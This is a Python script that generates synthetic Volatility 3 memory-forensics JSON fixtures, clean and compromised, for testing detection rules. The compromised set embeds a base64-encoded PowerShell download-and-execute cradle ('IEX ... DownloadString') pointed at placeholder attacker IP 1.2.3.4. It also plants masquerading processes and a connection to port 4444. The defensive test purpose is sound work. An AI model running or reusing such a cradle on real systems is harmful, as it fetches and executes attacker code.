"""Generate SYNTHETIC Volatility 3 JSON output for tests.

These are not from a real memory image. They reproduce the exact shape of
`vol -r json` output for Volatility 3 2.28 (column names, __children,
ISO-8601 times, hex-string hexdumps) so the rules can be tested without a
multi-GB image.

  clean/        stock Windows 7 SP1 x64 process layout (MemLabs-like, DumpIt running)
  compromised/  clean + planted artefacts, one or more per rule family

IP addresses: 93.184.216.34 (example.com) for benign browsing, 1.2.3.4 as an
arbitrary placeholder for "attacker". Neither implies anything about real hosts.

Run:  python tests/make_fixtures.py
"""

from __future__ import annotations

import base64
import json
from pathlib import Path

HERE = Path(__file__).parent / "fixtures"
T0 = "2019-12-11T14:30:"  # boot minute


def t(sec: int) -> str:
    m, s = divmod(sec, 60)
    return f"2019-12-11T{14 + (30 + m) // 60:02d}:{(30 + m) % 60:02d}:{s:02d}+00:00"


def proc(pid, ppid, name, start, exit_=None, threads=5, off=None):
    return {"PID": pid, "PPID": ppid, "ImageFileName": name, "Offset(V)": off or (0xFFFFFA8000000000 + pid * 0x1000),
            "Threads": threads if exit_ is None else 0, "Handles": None if exit_ else 100, "SessionId": 1,
            "Wow64": False, "CreateTime": t(start), "ExitTime": t(exit_) if exit_ else None,
            "File output": "Disabled", "__children": []}


SYS32 = "C:\\Windows\\system32\\"
CLEAN_PROCS = [
    # pid, ppid, name, start, exit, cmdline
    (4, 0, "System", 0, None, None),
    (268, 4, "smss.exe", 1, None, "\\SystemRoot\\System32\\smss.exe"),
    (344, 268, "smss.exe", 2, 4, None),          # session-0 smss: exited
    (392, 268, "smss.exe", 3, 5, None),          # session-1 smss: exited
    (352, 344, "csrss.exe", 3, None, "%SystemRoot%\\system32\\csrss.exe ObjectDirectory=\\Windows"),
    (400, 344, "wininit.exe", 3, None, "wininit.exe"),
    (412, 392, "csrss.exe", 4, None, "%SystemRoot%\\system32\\csrss.exe ObjectDirectory=\\Windows"),
    (460, 392, "winlogon.exe", 4, None, "winlogon.exe"),
    (500, 400, "services.exe", 5, None, SYS32 + "services.exe"),
    (516, 400, "lsass.exe", 5, None, SYS32 + "lsass.exe"),
    (524, 400, "lsm.exe", 5, None, SYS32 + "lsm.exe"),
    (620, 500, "svchost.exe", 7, None, SYS32 + "svchost.exe -k DcomLaunch"),
    (700, 500, "svchost.exe", 8, None, SYS32 + "svchost.exe -k RPCSS"),
    (780, 500, "svchost.exe", 8, None, SYS32 + "svchost.exe -k LocalServiceNetworkRestricted"),
    (820, 500, "svchost.exe", 9, None, SYS32 + "svchost.exe -k netsvcs"),
    (1100, 500, "spoolsv.exe", 12, None, SYS32 + "spoolsv.exe"),
    (1160, 500, "VBoxService.ex", 13, None, SYS32 + "VBoxService.exe"),
    (1800, 500, "taskhost.exe", 40, None, '"taskhost.exe"'),
    (1880, 460, "userinit.exe", 40, 45, None),   # exits after starting explorer
    (1900, 780, "dwm.exe", 41, None, '"C:\\Windows\\system32\\Dwm.exe"'),
    (1920, 1880, "explorer.exe", 41, None, "C:\\Windows\\Explorer.EXE"),
    (2010, 1920, "VBoxTray.exe", 50, None, '"C:\\Windows\\System32\\VBoxTray.exe"'),
    (2100, 500, "SearchIndexer.", 60, None, SYS32 + "SearchIndexer.exe /Embedding"),
    (2200, 1920, "iexplore.exe", 300, None, '"C:\\Program Files\\Internet Explorer\\iexplore.exe"'),
    (2300, 2200, "iexplore.exe", 301, None, '"C:\\Program Files (x86)\\Internet Explorer\\IEXPLORE.EXE" SCODEF:2200 CREDAT:79873'),
    (2400, 1920, "cmd.exe", 400, None, '"C:\\Windows\\system32\\cmd.exe"'),
    (2410, 412, "conhost.exe", 400, None, "\\??\\C:\\Windows\\system32\\conhost.exe"),
    (2600, 1920, "notepad.exe", 500, None, '"C:\\Windows\\system32\\NOTEPAD.EXE" C:\\Users\\alice\\notes.txt'),
    (2900, 1920, "DumpIt.exe", 900, None, '"C:\\Users\\alice\\Desktop\\DumpIt.exe"'),
    (2910, 412, "conhost.exe", 900, None, "\\??\\C:\\Windows\\system32\\conhost.exe"),
    (2050, 1920, "calc.exe", 200, 250, None),    # ran earlier, exited
]

ENC = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')".encode("utf-16le")).decode()
BAD_PROCS = [
    (3100, 1920, "lsass.exe", 600, None, "C:\\Users\\Public\\lsass.exe"),           # parent, instances, path
    (3200, 500, "scvhost.exe", 610, None, "C:\\Windows\\scvhost.exe -k netsvcs"),   # masquerade
    (3300, 1920, "WINWORD.EXE", 620, None, '"C:\\Program Files\\Microsoft Office\\Office14\\WINWORD.EXE" /n "C:\\Users\\alice\\Downloads\\invoice.doc"'),
    (3400, 3300, "powershell.exe", 625, None, f"powershell.exe -nop -w hidden -enc {ENC}"),  # lineage, cmdline
]
HIDDEN = (3500, 1920, "svc_update.exe", 630)  # psscan only, no exit time


def hexdump(b: bytes) -> str:
    return b.hex(" ")


MZ = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 48
JIT = b"\x48\x89\x5c\x24\x08\x57\x48\x83\xec\x20" + b"\xcc" * 54


def malfind_row(pid, name, start, data, notes=None):
    return {"PID": pid, "Process": name, "Start VPN": start, "End VPN": start + 0xFFFF,
            "Tag": "VadS", "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 16,
            "PrivateMemory": 1, "File output": "Disabled", "Notes": notes,
            "Hexdump": hexdump(data), "Disasm": "...", "__children": []}


def net(pid, owner, proto, laddr, lport, faddr, fport, state, sec):
    return {"Offset": 0x3E000000 + pid * 0x10 + lport, "Proto": proto, "LocalAddr": laddr,
            "LocalPort": lport, "ForeignAddr": faddr, "ForeignPort": fport, "State": state,
            "PID": pid, "Owner": owner, "Created": t(sec), "__children": []}


CLEAN_NET = [
    net(620, "svchost.exe", "TCPv4", "0.0.0.0", 135, "0.0.0.0", 0, "LISTENING", 7),
    net(516, "lsass.exe", "TCPv4", "0.0.0.0", 49155, "0.0.0.0", 0, "LISTENING", 6),
    net(4, "System", "TCPv4", "10.0.2.15", 139, "0.0.0.0", 0, "LISTENING", 3),
    net(820, "svchost.exe", "UDPv4", "0.0.0.0", 5355, "*", 0, None, 9),
    net(2300, "iexplore.exe", "TCPv4", "10.0.2.15", 49170, "93.184.216.34", 443, "ESTABLISHED", 320),
    net(2300, "iexplore.exe", "TCPv4", "10.0.2.15", 49171, "93.184.216.34", 80, "CLOSED", 321),
    net(700, "svchost.exe", "TCPv6", "::", 135, "::", 0, "LISTENING", 8),
    net(820, "svchost.exe", "TCPv4", "10.0.2.15", 49180, "10.0.2.2", 445, "ESTABLISHED", 400),
]
BAD_NET = [
    net(3400, "powershell.exe", "TCPv4", "10.0.2.15", 49200, "1.2.3.4", 4444, "ESTABLISHED", 626),
    net(2600, "notepad.exe", "TCPv4", "10.0.2.15", 49201, "1.2.3.4", 443, "ESTABLISHED", 640),
]
CLEAN_MAL = [malfind_row(2300, "iexplore.exe", 0x3A0000, JIT)]
BAD_MAL = [malfind_row(2600, "notepad.exe", 0x2B0000, MZ, "MZ header")]


def build(procs, hidden, nets, mal):
    pslist = [proc(pid, ppid, n, s, e) for pid, ppid, n, s, e, _ in procs]
    psscan = [dict(p, **{"Offset(V)": None, "Offset(P)": 0x3F000000 + p["PID"] * 0x80}) for p in pslist]
    for p in psscan:
        p.pop("Offset(V)")
    for pid, ppid, n, s in hidden:
        h = proc(pid, ppid, n, s)
        h["Offset(P)"] = 0x3F000000 + pid * 0x80
        h.pop("Offset(V)")
        psscan.append(h)
    # pslist (EPROCESS list walk) would not normally show long-exited processes;
    # keep exited ones only in psscan, as on a real image.
    pslist = [p for p in pslist if p["ExitTime"] is None or p["ImageFileName"] == "userinit.exe"]
    cmd = [{"PID": pid, "Process": n, "Args": c if c else
            f"Required memory at {0x7fffffd5020 + pid:#x} is not valid (process exited?)",
            "__children": []}
           for pid, _, n, _, e, c in procs if e is None]
    return {"pslist": pslist, "psscan": psscan, "cmdline": cmd, "netscan": nets, "malfind": mal}


def main():
    sets = {
        "clean": build(CLEAN_PROCS, [], CLEAN_NET, CLEAN_MAL),
        "compromised": build(CLEAN_PROCS + BAD_PROCS, [HIDDEN], CLEAN_NET + BAD_NET, CLEAN_MAL + BAD_MAL),
    }
    for name, plugins in sets.items():
        d = HERE / name
        d.mkdir(parents=True, exist_ok=True)
        for key, rows in plugins.items():
            # Volatility writes a leading newline, then indented, key-sorted JSON.
            (d / f"{key}.json").write_text("\n" + json.dumps(rows, indent=2, sort_keys=True) + "\n")
        print(f"wrote {d}")


if __name__ == "__main__":
    main()
